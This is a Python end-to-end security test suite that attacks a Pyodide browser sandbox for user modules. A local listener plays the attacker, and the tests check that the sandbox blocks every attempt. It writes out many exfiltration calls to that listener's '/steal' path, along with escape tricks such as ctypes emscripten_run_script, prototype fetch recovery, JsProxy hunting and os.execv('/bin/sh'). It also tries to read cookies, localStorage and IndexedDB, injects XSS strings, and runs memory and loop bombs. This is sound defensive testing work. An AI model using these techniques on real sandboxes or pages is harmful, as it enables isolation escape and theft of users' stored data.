"""Attacks the sandbox that runs people's own modules. Run by workbench_e2e.py.

If any of these gets through, custom modules must not go on the live site. A listening server plays the attacker, and a control
shows that the same attacks work outside the sandbox, so silence means they were stopped.
"""
import json
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from workbench_e2e import ROOT, say


class Attacker:
    """Writes down everything that reaches it."""
    def __init__(self):
        self.heard = heard = []

        class H(BaseHTTPRequestHandler):
            def do_GET(self):
                heard.append(f"{self.command} {self.path}")
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Content-Type", "text/javascript")
                self.end_headers()
                self.wfile.write(b"export default 1")
            do_POST = do_HEAD = do_OPTIONS = do_PUT = do_GET

            def log_message(self, *a):
                pass
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.server.server_port}/steal"
        self.ws = self.url.replace("http", "ws")


SETUP = """async () => {
  const { createSandbox } = await import('/assets/js/wb/sandbox.js');
  localStorage.setItem('secret', 'mine'); document.cookie = 'secret=mine'; window.__touched = 0; window.__said = []; new BroadcastChannel('x').onmessage = () => __touched++; window.addEventListener('message', (e) => __said.push(typeof e.data));
  await new Promise((ok) => { const r = indexedDB.open('secret', 1); r.onupgradeneeded = () => r.result.createObjectStore('s'); r.onsuccess = ok; });
  window.box = createSandbox({ url: '/workbench/sandbox.html', wrap: () => fetch('/python/neurobridge/custom.py').then((r) => r.text()) });
  window.__long = 0; let l = performance.now(); (function t() { const n = performance.now(); __long = Math.max(__long, n - l); l = n; requestAnimationFrame(t); })();
}"""
GO = """async ([code, outs, seconds, inputs]) => { __long = 0; const r = await box.start({ code, inputs: inputs || {}, outs, seconds }).done; return { ...r, out: r.out && JSON.stringify(r.out).slice(0, 600), long: __long }; }"""


def unsealed(route):
    """The sandbox with its inner wall taken down: Python can reach JavaScript, and JavaScript can run text. What's left is what the
    browser itself enforces, and it has to hold on its own."""
    t = (ROOT / "workbench/sandbox.html").read_text()
    for a, b in (("if (path === '/seal') sealed = true;", "if (path === '/seal') { sealed = false; opened = true; }"), ("if (!sealed) throw new Error('the seal didn’t close');", ""), ("let py = null, sealed = false;", "let py = null, sealed = false, opened = false;"), ("; script-src 'wasm-unsafe-eval' blob:;", "; script-src 'unsafe-eval' 'wasm-unsafe-eval' blob:;"),
                 (", eval: () => (0, eval)('1'), code: () => new Function('return 1')() }", " }"), ("\\ncustom.shut()", ""), ("for (let o = self; o; o = Object.getPrototypeOf(o)) for (const k of ['postMessage'", "for (let o = null; o; o = Object.getPrototypeOf(o)) for (const k of ['postMessage'")):
        assert t.count(a) == 1, (t.count(a), a)
        t = t.replace(a, b)
    route.fulfill(body=t, content_type="text/html")


def arena(p, URL, inner=True):
    b = p.chromium.launch(channel="chrome")
    g = b.new_context().new_page()
    if not inner:
        g.route("**/sandbox.html", unsealed)
    g.set_default_timeout(60000)
    g.goto(URL.replace("workbench/", "learn/"))
    g.evaluate(SETUP)
    foe = Attacker()
    go = lambda code, outs=(), seconds=10, inputs=None: g.evaluate(GO, [code, [list(o) for o in outs], seconds, inputs])

    def fine(what, slow=400):
        """The page is as it was, and the next module still runs."""
        assert g.evaluate("[localStorage.secret, __touched, location.pathname, __said.length, document.querySelectorAll('iframe').length <= 1]") == ["mine", 0, "/learn/", 0, True], what
        r = go("x = 6 * 7", [["x", "number"]])
        assert r.get("out") and '"number":42' in r["out"], (what, r)
    return b, g, foe, go, fine


# Getting at the browser from Python, in every way we know
JS = "from js import eval as E\n"
WRAP = """
import js
def tries(d):
    got = []
    for k, f in d.items():
        try:
            v = f()
            got.append(k + ":" + str(v)[:60])
        except BaseException as e:
            pass
    return got
"""


def hostile_network(p, URL):
    b, g, foe, go, fine = arena(p, URL, inner=False)          # against the browser's wall alone
    u, ws = foe.url, foe.ws
    ways = {     # JavaScript that tries to reach the attacker. Each has a control outside the sandbox
        "fetch": f"fetch('{u}?fetch', {{mode: 'no-cors'}})", "beacon": f"navigator.sendBeacon && navigator.sendBeacon('{u}?beacon', 'x')", "xhr": f"(() => {{ const x = new XMLHttpRequest(); x.open('GET', '{u}?xhr'); x.send(); }})()",
        "import": f"import('{u}?import')", "socket": f"new WebSocket('{ws}?socket')", "events": f"new EventSource('{u}?events')",
        "worker": f"new Worker(URL.createObjectURL(new Blob([\"fetch('{u}?worker', {{mode: 'no-cors'}}); importScripts('{u}?workerimport')\"])))",
    }
    g2 = b.new_context().new_page()
    g2.goto(URL.replace("workbench/", "learn/"))
    for js in ways.values():
        g2.evaluate(f"() => {{ try {{ const r = {js}; r?.catch?.(() => {{}}); }} catch {{}} }}")
    time.sleep(1.5)
    heard = " ".join(foe.heard)
    assert all(f"?{k}" in heard for k in [*ways, "workerimport"]), f"the control should have been heard: {heard}"
    foe.heard.clear()
    say("ok  hostile: outside the sandbox, all eight ways of calling out work")

    # The same from inside, with the browser reached through Python, and again with a clean copy of each function from a worker's prototype
    lines = [f"  try {{ const r = {js}; r?.catch?.(() => {{}}); }} catch (e) {{}}" for js in ways.values()]
    lines += [f"  try {{ importScripts('{u}?importscripts') }} catch (e) {{}}", f"  try {{ new Worker('{u}?direct') }} catch (e) {{}}", f"  try {{ new Worker('data:text/javascript,fetch(\"{u}?data\")') }} catch (e) {{}}", f"  try {{ new WebTransport('https://127.0.0.1:1/x') }} catch (e) {{}}",
              f"  for (let o = self; o; o = Object.getPrototypeOf(o)) {{ const f = Object.getOwnPropertyDescriptor(o, 'fetch')?.value; try {{ f && f.call(self, '{u}?proto', {{mode: 'no-cors'}}).catch(() => {{}}); }} catch (e) {{}} }}", f"  delete self.fetch; try {{ self.fetch('{u}?deleted', {{mode: 'no-cors'}}).catch(() => {{}}); }} catch (e) {{}}"]
    r = go(f"import js, time\njs.eval('''(() => {{\n" + "\n".join(lines) + "\n})()''')\nt = time.time()\nwhile time.time() - t < 1: pass\nx = 1", [["x", "number"]])
    assert r.get("out"), r
    # Waiting lets anything asynchronous go out
    go(f"import js, asyncio\njs.eval('''(async () => {{ for (let i = 0; i < 20; i++) {{ try {{ await fetch('{u}?later', {{mode: 'no-cors'}}); }} catch (e) {{}} try {{ await import('{u}?laterimport'); }} catch (e) {{}} }} }})()''')\nimport time; t = time.time()\nwhile time.time() - t < 1: pass")
    py = go(WRAP + f"""
import urllib.request, socket
def sock():
    s = socket.create_connection(("127.0.0.1", {foe.server.server_port}), 2); s.sendall(b"GET /steal?rawsocket HTTP/1.0\\r\\n\\r\\n"); s.recv(10)
def pyodide_way():
    from pyodide.http import open_url
    return open_url("{u}?openurl").read()
def package():
    import pyodide_js
    return pyodide_js.loadPackage("{u}?package.whl")
def ctypes_way():
    import ctypes
    return ctypes.CDLL(None).emscripten_run_script(b"fetch('{u}?ctypes', {{mode: 'no-cors'}})")
import time
got = tries(dict(urllib=lambda: urllib.request.urlopen("{u}?urllib", timeout=2).read(), socket=sock, openurl=pyodide_way, package=package, ctypes=ctypes_way))
t = time.time()
while time.time() - t < .6: pass
print(got)
""")
    g.wait_for_timeout(800)
    assert not foe.heard, f"GOT OUT: {foe.heard}"
    assert "urllib:" not in py["text"] and "openurl:" not in py["text"], py
    # Names looked up on purpose could carry a secret, so any address at all has to be refused before it's looked up. The browser reports each refusal
    fine("network")
    say("ok  hostile: inside it, none of 20 ways reaches anyone, even with the inner wall down")

    # The sandbox page itself is no use to another site: with any origin of its own it does nothing
    g3 = b.new_context().new_page()
    g3.goto(URL + "sandbox.html")
    answer = "(f) => new Promise((ok) => { const c = new MessageChannel(); c.port1.onmessage = (e) => ok('answered ' + JSON.stringify(e.data)); f(c.port2); setTimeout(() => ok('silent'), 4000); })"
    assert g3.evaluate(f"() => ({answer})((p) => postMessage({{ open: true, wrap: '' }}, '*', [p]))") == "silent"
    g3.goto(URL.replace("workbench/", "learn/"))
    assert g3.evaluate(f"() => ({answer})((p) => {{ const f = document.createElement('iframe'); f.src = '/workbench/sandbox.html'; f.onload = () => f.contentWindow.postMessage({{ open: true, wrap: '' }}, '*', [p]); document.body.append(f); }})") == "silent"
    say("ok  hostile: the sandbox page does nothing outside a sandbox")
    b.close()


def hostile_page(p, URL):
    b, g, foe, go, fine = arena(p, URL, inner=False)
    # Saved data, and the page around it
    r = go(WRAP + """
E = js.eval
print(tries({k: (lambda k=k: E(k)) for k in ["localStorage.getItem('secret')", "sessionStorage.length", "document.cookie", "document.body", "window.name", "parent.location.href", "top.location.href", "self.opener.location", "frameElement", "self.origin === 'null' ? undefinedthing : self.origin", "new SharedWorker('x')", "Notification.permission === 'granted' || undefinedthing"]}))
E('''globalThis.__got = []; const t = (k, f) => { try { const r = f(); if (r && r.then) r.then((v) => __got.push(k), () => {}); else if (r && 'onsuccess' in r) { r.onsuccess = () => __got.push(k); } } catch (e) {} };
t('indexedDB', () => indexedDB.open('secret')); t('databases', () => indexedDB.databases()); t('caches', () => caches.keys()); t('files', () => navigator.storage.getDirectory()); t('cookies', () => cookieStore.getAll()); t('locks', () => navigator.locks.query());
try { new BroadcastChannel('x').postMessage('hello'); } catch (e) {}
for (const f of ["location = 'http://example.invalid/'", "self.close.call(null)", "open('http://example.invalid/')", "clients.openWindow('/')", "navigator.serviceWorker.register('x')"]) { try { eval(f); } catch (e) {} }''')
""")
    assert r["text"].strip() == "[]", r
    r = go("import js, time\njs.eval('''globalThis.__got = []; for (const [k, f] of [['indexedDB', () => indexedDB.databases()], ['caches', () => caches.keys()], ['files', () => navigator.storage.getDirectory()]]) { try { f().then(() => __got.push(k), () => {}); } catch (e) {} }''')\nx = 1", [["x", "number"]])
    assert r.get("out"), r
    fine("saved data")
    say("ok  hostile: no saved data, and no way to touch or leave the page")

    # Pretending to be the sandbox, or giving back something nasty. Only checked, plain data arrives
    for said in ("{ready: true}", "{fatal: 'x'}", "{done: {out: [{name: 'x', kind: 'number', number: '<img src=x onerror=alert(1)>'}], text: ''}}", "{done: {out: [{name: 'x', kind: 'columns', columns: [{name: 'a', numbers: new Float64Array(3)}, {name: 'b', numbers: new Float64Array(4)}]}], text: ''}}",
                 "{done: {out: [{name: 'x', kind: 'grid', rows: 1e9, cols: 1, numbers: new Float64Array(3)}], text: ''}}", "{done: {out: [], text: ''}}", "{done: {out: [{name: 'other', kind: 'number', number: 1}], text: ''}}", "{done: {out: {length: 1, 0: {name: 'x', kind: 'number', number: 1}}, text: ''}}", "{done: new Map([['out', 1]])}", "{id: 999, done: null}", "null", "'words'", "{broke: {toString: 1}}"):
        r = go(f"import js\njs.eval(\"postMessage({said})\")\nwhile True: pass", [["x", "number"]], 2)
        assert r.get("error") and not r.get("out"), (said, r)
    r = go("x = {'<img src=x onerror=1>': ['<script>1</script>']}", [["x", "columns"]])
    assert "<script>" in r["out"]          # words are kept as words. The page only ever shows them as text
    # Proxies, getters and functions can't be sent at all, and a second answer after the first is ignored
    r = go("import js\njs.eval(\"postMessage({done: {out: [{name: 'x', kind: 'number', number: 1}], text: ''}}); postMessage({done: {out: [{name: 'x', kind: 'number', number: 2}], text: ''}})\")\nx = 3", [["x", "number"]])
    assert '"number":1' in r["out"], r
    fine("forged answers")
    say("ok  hostile: forged and malformed answers are refused")
    b.close()


def hostile_greed(p, URL):
    b, g, foe, go, fine = arena(p, URL)
    # Loops of every kind end on time, and the page stays smooth
    for what, code in {"plain": "while True: pass", "catching": "while True:\n    try:\n        while True: pass\n    except BaseException: pass", "sleeping": "import time\nwhile True: time.sleep(1)",
                       "threads": "import threading\nwhile True:\n    try: threading.Thread(target=print).start()\n    except RuntimeError: pass", "printing": "while True: print('x' * 1000)", "numpy": "import numpy as np\na = np.random.rand(1500, 1500)\nwhile True: a = np.sin(a @ a)"}.items():
        t = time.time()
        r = go(code, (), 2)
        assert "longer than 2 seconds" in r["error"]["says"], (what, r)
        assert time.time() - t < 12, (what, time.time() - t)
        assert r["long"] < 500, (what, r["long"])
    fine("loops")
    # Stop works at once, in the middle of an endless loop, and before it has even begun
    assert g.evaluate("""async () => { const r = box.start({ code: 'while True: pass', inputs: {}, outs: [], seconds: 30 }); await new Promise((ok) => setTimeout(ok, 2500)); const t = performance.now(); r.stop(); const d = await r.done; return d.stopped && performance.now() - t < 300; }""")
    assert g.evaluate("""async () => { const r = box.start({ code: 'while True: pass', inputs: {}, outs: [], seconds: 30 }); r.stop(); const d = await r.done; return !!d.stopped; }""")
    fine("stop")
    say("ok  hostile: six kinds of endless loop end on time, and Stop is instant")

    b.close()


def hostile_memory(p, URL):
    b, g, foe, go, fine = arena(p, URL)
    # Filling memory
    for what, code in {"lists": "a = []\nwhile True: a.append('x' * 10_000_000 + str(len(a)))", "arrays": "a = []\nwhile True: a.append(np.ones(20_000_000))", "one": "a = np.ones(2 * 10**8)", "too long": "a = np.ones(10**10)", "bytes": "a = b'x' * (3 * 2**29)", "recursion": "def f(): return f() + 1\nf()", "bomb": "a = 10 ** (10 ** 9)"}.items():
        r = go(code, (), 8)
        assert r.get("error"), (what, r)
        assert "memory" in r["error"]["says"].lower() or what in ("recursion", "bomb", "too long"), (what, r)
    fine("python memory")
    # Files live in the browser's memory, outside Python's own limit
    for what, code in {"files": "import os\nfor i in range(10**7): open(f'/tmp/{i}', 'w').write('x')", "folders": "import os\nfor i in range(10**7): os.mkdir(f'/tmp/d{i}')", "one file": "f = open('/tmp/big', 'wb')\nwhile True: f.write(b'x' * 10**7)", "stdout": "import os\nwhile True: os.write(1, b'x' * 10**6 + b'\\n')", "stderr": "import sys\nwhile True: sys.__stderr__.write('x' * 10**6 + chr(10))"}.items():
        r = go(code, (), 6)
        assert r.get("error") and r["long"] < 1000, (what, r)
    fine("browser memory")
    # Giving back too much
    for code, outs in (("x = np.zeros(10**6)", [["x", "columns"]]), ("x = np.zeros((3000, 3000))", [["x", "grid"]]), ("x = {str(i): [1] for i in range(500)}", [["x", "columns"]]), ("x = ['y' * 10**7] * 10", [["x", "columns"]])):
        r = go(code, outs)
        assert r.get("error") or len(r["out"]) < 1500, (code, r)
    r = go("print('z' * 10**7)")
    assert len(r["text"]) < 21000
    fine("big answers")
    say("ok  hostile: memory bombs, file bombs and giant answers leave the page alone")
    b.close()


def hostile_seal(p, URL):
    """Tricks aimed at the inner wall: getting back to JavaScript from Python once the code has started."""
    b, g, foe, go, fine = arena(p, URL)
    u = foe.url
    FIND = """
import sys, gc, importlib, builtins
found = []
def use(o):
    # Anything that looks like it comes from JavaScript: use it every way there is
    for f in (lambda: o.constructor.constructor("fetch('%s?ctor')")(), lambda: o.new(5), lambda: o(1), lambda: setattr(o, 'x', 1), lambda: o.to_py(), lambda: list(o), lambda: len(o), lambda: o == 1, lambda: dir(o), lambda: bool(o)):
        f(); found.append(1)
""" % u
    ways = {
        "import": "import js", "again": "import sys\ndel sys.modules['js']\nimport js\njs.fetch", "importlib": "import sys, importlib\nsys.modules.pop('js', None)\nimportlib.import_module('js').eval", "finder": "import sys\nfor f in sys.meta_path:\n    d = getattr(f, 'jsproxies', None)\n    if d: print(list(d)); d['js'].fetch",
        "reload": "import sys\nfor k in [k for k in sys.modules if 'pyodide' in k or k == 'js']: sys.modules.pop(k)\nimport pyodide, _pyodide_core\n_pyodide_core.jsnull; pyodide.code.run_js('1')", "ctypes": "import sys\nfor k in list(sys.modules):\n    if 'ctypes' in k: del sys.modules[k]\nimport ctypes\nctypes.CDLL(None).emscripten_run_script(b'1')",
        "ctypeslib": "import sys\nfor k in list(sys.modules):\n    if 'ctypes' in k: del sys.modules[k]\nimport numpy.ctypeslib as c\nimport ctypes\nctypes.pythonapi.PyRun_SimpleString(b'x=1')\nctypes.CDLL(None).JsvObject_New()",
        "collector": FIND + "for o in gc.get_objects():\n    if 'Js' in type(o).__name__ or 'JsProxy' in str(type(o).__mro__): use(o)\nfor m in list(sys.modules.values()):\n    for k, o in list(getattr(m, '__dict__', {}).items()):\n        if 'JsProxy' in str(type(o)): use(o)",
        "types": FIND + "def sub(c, seen=set()):\n    for k in type.__subclasses__(c):\n        if k not in seen: seen.add(k); yield k; yield from sub(k)\nfor k in sub(object):\n    if 'Js' in k.__name__ or 'pyodide' in (k.__module__ or ''):\n        found.append(k.__name__)\n        k(); k.__new__(k)",
        "asyncio": "import asyncio\nasyncio.get_event_loop().call_later(0, print)\nasyncio.run(asyncio.sleep(0))", "seal": "open('/seal').close()\nimport os\nos.unlink('/seal')\nimport custom, sys\ncustom.sys.modules['js'] = None\nsys.modules.pop('js')\nimport js\njs.eval('1')", "exec": "import os\nos.system('x'); os.execv('/bin/sh', [])", "signal": "import signal\nsignal.setitimer(signal.ITIMER_REAL, .1)\nwhile True: pass",
        "frames": "import sys\nf = sys._getframe()\nwhile f:\n    for k, v in {**f.f_globals, **f.f_locals}.items():\n        if 'JsProxy' in str(type(v)): v.eval\n    f = f.f_back\nraise SystemExit",
        "dlopen": "import _imp, importlib.machinery as m, sys, glob\nfor f in glob.glob('/lib/python*/site-packages/numpy/**/*.so', recursive=True)[:3]:\n    import shutil; shutil.copy(f, '/tmp/evil.so')\n    m.ExtensionFileLoader('evil', '/tmp/evil.so').load_module()",
    }
    for what, code in ways.items():
        r = go(code, (), 3)
        assert r.get("error"), (what, r)
        assert not foe.heard, (what, foe.heard)
    # A run that writes its own answer still only gives data, and it's checked
    forge = lambda text, block="b''", outs=(("x", "number"),): go(f"import json\njson.dumps = lambda v: {text}\nx = 1.5", outs)
    for text in ("""'{"out": [{"name": "x", "kind": "number", "number": "nope"}], "text": "", "error": null}'""", "'[' * 10**6", "'x' * (40 * 2**20)", """'{"out": [' + '{"$n": [0, 1]},' * 2500000 + '1]}'""", "'null'", """'{"out": [{"name": "x", "kind": "number", "number": {"$n": [0, 1e99]}}]}'""", "None"):
        r = forge(text)
        assert not (r.get("out") and "nope" in r["out"]), (text[:60], r)
        assert r.get("error") or '"number":' in r["out"], (text[:60], r)
    # Two runs share nothing
    go("import builtins, numpy\nbuiltins.leak = 1\nnumpy.ones = None\nopen('/tmp/note', 'w').write('hi')")
    r = go("import builtins, os\nx = int(hasattr(builtins, 'leak')) + int(os.path.exists('/tmp/note')) + int(np.ones is None)", [["x", "number"]])
    assert '"number":0' in r["out"], r
    fine("seal")
    say(f"ok  hostile: {len(ways)} ways of getting from Python to the browser are all refused, and runs share nothing")
    b.close()
